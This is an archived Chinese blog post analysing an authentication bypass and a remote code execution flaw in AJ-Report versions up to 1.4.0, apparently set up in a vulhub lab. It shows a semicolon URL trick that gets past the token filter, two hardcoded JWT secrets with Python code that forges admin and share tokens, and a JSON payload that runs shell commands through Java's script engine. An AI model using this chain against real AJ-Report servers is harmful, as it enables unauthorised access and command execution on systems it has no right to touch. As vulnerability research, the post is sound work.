---
title: AJ-Report 认证绕过与远程代码执行漏洞分析
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2025/03/AJ-Report-%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E4%B8%8E%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90
published_at: '2025-03-20'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: 之前打ctf线下赛遇到过这个系统，一直想分析来着，搁置到现在。。。 影响版本<=1.4.0 环境搭建无敌的p神没得说，还贴心配置了调试端口 https://github.com/vulhub/vulhub/blob/master/aj-report/CNVD-2024-15077/README.zh-cn.md
  权限绕...
license: 版权归原作者所有
content_hash: sha256:6983311d3a3f0c9b692a99f7ba5dfd49c0f8e593729c69690962bf9cd6a72797
---

> **原文标题**：AJ-Report 认证绕过与远程代码执行漏洞分析
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2025/03/AJ-Report-%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E4%B8%8E%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90>
> **发布日期**：2025-03-20 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

之前打ctf线下赛遇到过这个系统，一直想分析来着，搁置到现在。。。

## 影响版本

<=1.4.0

## 环境搭建

无敌的p神没得说，还贴心配置了调试端口

<https://github.com/vulhub/vulhub/blob/master/aj-report/CNVD-2024-15077/README.zh-cn.md>

## 权限绕过

这类的漏洞一般就是Filter之类的写的有问题导致的权限绕过，直接来到TokenFilter

![image.png](./images/01.webp)

可以看到这里直接用了`getRequestURI` 获取的接口，这个东西之前就爆出来有解析差异导致的权限绕过，下面刚刚好有个url包含`swagger-ui` 就直接放行，那么利用`;` 就可以直接绕过权限校验

![image.png](./images/02.webp)

可以看到这样直接就绕过了权限校验，之前没分析过，借此分析一下。

### Tomcat和getRequestURI结合导致的权限绕过

tomcat的处理在`CoyoteAdapter.service()` 方法中，这里我对`getRequestURI` 和这个`service` 都下了断点，首先在`service` 断住了，说明是tomcat先处理url，调用栈如下

```java
service:303, CoyoteAdapter (org.apache.catalina.connector)
service:374, Http11Processor (org.apache.coyote.http11)
process:65, AbstractProcessorLight (org.apache.coyote)
process:868, AbstractProtocol$ConnectionHandler (org.apache.coyote)
doRun:1590, NioEndpoint$SocketProcessor (org.apache.tomcat.util.net)
run:49, SocketProcessorBase (org.apache.tomcat.util.net)
runWorker:1149, ThreadPoolExecutor (java.util.concurrent)
run:624, ThreadPoolExecutor$Worker (java.util.concurrent)
run:61, TaskThread$WrappingRunnable (org.apache.tomcat.util.threads)
run:750, Thread (java.lang)
```

最终的分号处理是在`parsePathParameters` ，跟一下具体的处理过程

![image.png](./images/03.webp)

可以看到最终的处理是将`;` 后的给截断了，如果截断之后还有第二个那么就继续循环处理直到没有，具体的一步步这里就不写了太多了，但是似乎并没有返回什么，先继续往下

```java
if (pathParamEnd >= 0) {
    if (charset != null) {
        pv = new String(uriBC.getBuffer(), start + pathParamStart,
                    pathParamEnd - pathParamStart, charset);
    }
    // Extract path param from decoded request URI
    byte[] buf = uriBC.getBuffer();
    for (int i = 0; i < end - start - pathParamEnd; i++) {
        buf[start + semicolon + i]
            = buf[start + i + pathParamEnd];
    }
    uriBC.setBytes(buf, start,
            end - start - pathParamEnd + semicolon);
} else {
    if (charset != null) {
        pv = new String(uriBC.getBuffer(), start + pathParamStart,
                    (end - start) - pathParamStart, charset);
    }
    uriBC.setEnd(start + semicolon);
}
```

主要是这段代码

![image.png](./images/04.webp)

if中是在找到`;`之后的第一个`/` 处理情况，即将`/` 之后的直接覆盖`;到/` 之间的字符，而else就是在`;` 之后没找到`/` ，那么就直接去掉`;`之后的字符

![image.png](./images/05.webp)

最终url解析就如下

![image.png](./images/06.webp)

此时`getRequestURI()` 再进行获取

![image.png](./images/07.webp)

这里获取是直接返回原本的字符，不进行任何处理，而下面又有这样一段代码

```java
// swagger相关的直接放行
if (uri.contains("swagger-ui") || uri.contains("swagger-resources")) {
    filterChain.doFilter(request, response);
    return;
}
```

再加上tomcat处理映射是基于tomcat处理后的结果进行映射，所以导致了权限绕过

![image.png](./images/08.webp)

💡

小总结：

tomcat处理`/dataSetParam/verification/;swagger-ui`变为`/dataSetParam/verification`，而`getRequestURI()` 获取到的是原本不变的，但是路由映射用的又是tomcat处理的结果，所以导致这个差异解析能进行权限绕过

在`parsePathParameters`处理完还有`normalize` 的处理

![image.png](./images/09.webp)

这里注释写了处理的情况是`\ // /./ /../` 这四种，具体就不一步步分析了，直接看gpt结果

![image.png](./images/10.webp)

相当于是做一个标准化

### JWT硬编码导致的权限绕过

这里在上面的校验完成后会有一个jwt的校验

![image.png](./images/11.webp)

跟踪一下这里jwt是怎么生成的，一般的生成调用会在登录处

![image.png](./images/12.webp)

跟踪这个login的实现

![image.png](./images/13.webp)

在AccessUserServiceImpl.java下找到调用创建jwt的方法，跟进去得到创建逻辑

```java
public String createToken(String username, String uuid, Integer type, String tenantCode) {
    String token = JWT.create().withClaim("username", username).withClaim("uuid", uuid).withClaim("type", type).withClaim("tenant", tenantCode).sign(Algorithm.HMAC256(this.gaeaProperties.getSecurity().getJwtSecret()));
    return token;
}
```

这里跟进`getJwtSecret` 方法找到jwt的硬编码为`anji_plus_gaea_p@ss1234` ，根据逻辑生成一下token

```java
def getFakeToken():
    payload = {
        "type": 0,
        "uuid": "627750b8be86421d94facec7e4dba555",
        "tenant": "tenantCode",
        "username": "admin"
    }
    fakeToken = jwt.encode(payload,'anji_plus_gaea_p@ss1234',algorithm='HS256')
    print(fakeToken)
    return fakeToken
```

后面发现光有这个没啥用

```java
String shareToken = request.getHeader("Share-Token");

if (StringUtils.isBlank(token) && StringUtils.isBlank(shareToken)) {
    error(response);
    return;
}
```

这里会检测Share-Token，没设置这个的话在这里就抛异常了，这个的生成逻辑在JwtUtil.java下

```java
public class JwtUtil {

    private static final String JWT_SECRET = "aj-report";

    public static String createToken(String reportCode, String shareCode, Date expires) {
        return createToken(reportCode, shareCode, null, expires);
    }

    public static String createToken(String reportCode, String shareCode, String password, Date expires) {
        String token = JWT.create()
                .withIssuedAt(new Date())
                .withExpiresAt(expires)
                .withClaim("reportCode", reportCode)
                .withClaim("shareCode", shareCode)
                .withClaim("sharePassword", password)
                .sign(Algorithm.HMAC256(JWT_SECRET));
        return token;
    }
```

同样的是硬编码，这里的reportCode即对应下面的判断逻辑，你要访问的接口中有你传入的reportCode即可

![image.png](./images/14.webp)

```java
def getFakeShareToken():
    payload = {
        "shareCode": 1,
        "reportCode": "/dataSetParam", #通用性
        "exp": 1742358830,
        "sharePassword": 1
    }
    fakeShareToken = jwt.encode(payload,'aj-report',algorithm='HS256')
    print(fakeShareToken)
    return fakeShareToken
```

这样就可绕过权限校验，当然为了通用性，reportCode可直接设为`/`即可

![image.png](./images/15.webp)

## RCE分析

接口位置在`DataSetParamController.java`

```java
@PostMapping("/verification")
public ResponseBean verification(@Validated @RequestBody DataSetParamValidationParam param) {
    DataSetParamDto dto = new DataSetParamDto();
    dto.setSampleItem(param.getSampleItem());
    dto.setValidationRules(param.getValidationRules());
    return responseSuccessWithData(dataSetParamService.verification(dto));
}
```

跟进`verification` 方法，该方法有两个重写，不过我们传入的是对象，所以会走下面这个

```java
@Override
public Object verification(DataSetParamDto dataSetParamDto) {

    String validationRules = dataSetParamDto.getValidationRules();
    if (StringUtils.isNotBlank(validationRules)) {
        try {
            engine.eval(validationRules);
            if(engine instanceof Invocable){
                Invocable invocable = (Invocable) engine;
                Object exec = invocable.invokeFunction("verification", dataSetParamDto);
                ObjectMapper objectMapper = new ObjectMapper();
                if (exec instanceof Boolean) {
                    return objectMapper.convertValue(exec, Boolean.class);
                }else {
                    return objectMapper.convertValue(exec, String.class);
                }

            }

        } catch (Exception ex) {
            throw BusinessExceptionBuilder.build(ResponseCode.EXECUTE_JS_ERROR, ex.getMessage());
        }

    }
    return true;
}
```

`validationRules` 参数会流入`engine.eval()` 中，`engine` 为一个js引擎

```java
private ScriptEngine engine;
{
    ScriptEngineManager manager = new ScriptEngineManager();
    engine = manager.getEngineByName("JavaScript");
}
```

这个就很明显的Java调用js命令执行，参数构造参考DataSetParamDto类即可

```java
{
  "ParamName": "",
  "paramDesc": "",
  "paramType": "",
  "sampleItem": "1",
  "mandatory": true,
  "requiredFlag": 1,
  "validationRules": "function verification(data){a = new java.lang.ProcessBuilder(\"ls\", \"/\").start().getInputStream();r=new java.io.BufferedReader(new java.io.InputStreamReader(a));ss='';while((line = r.readLine()) != null){ss+=line};return ss;}"
}
```

![image.png](./images/16.webp)

后续这里的修复是把三个常用执行命令的类ban了

![image.png](./images/17.webp)

针对绕过暂时先不看了，差点又难产了。。。

## 参考

<https://xz.aliyun.com/news/7139>

<https://xz.aliyun.com/news/13897>
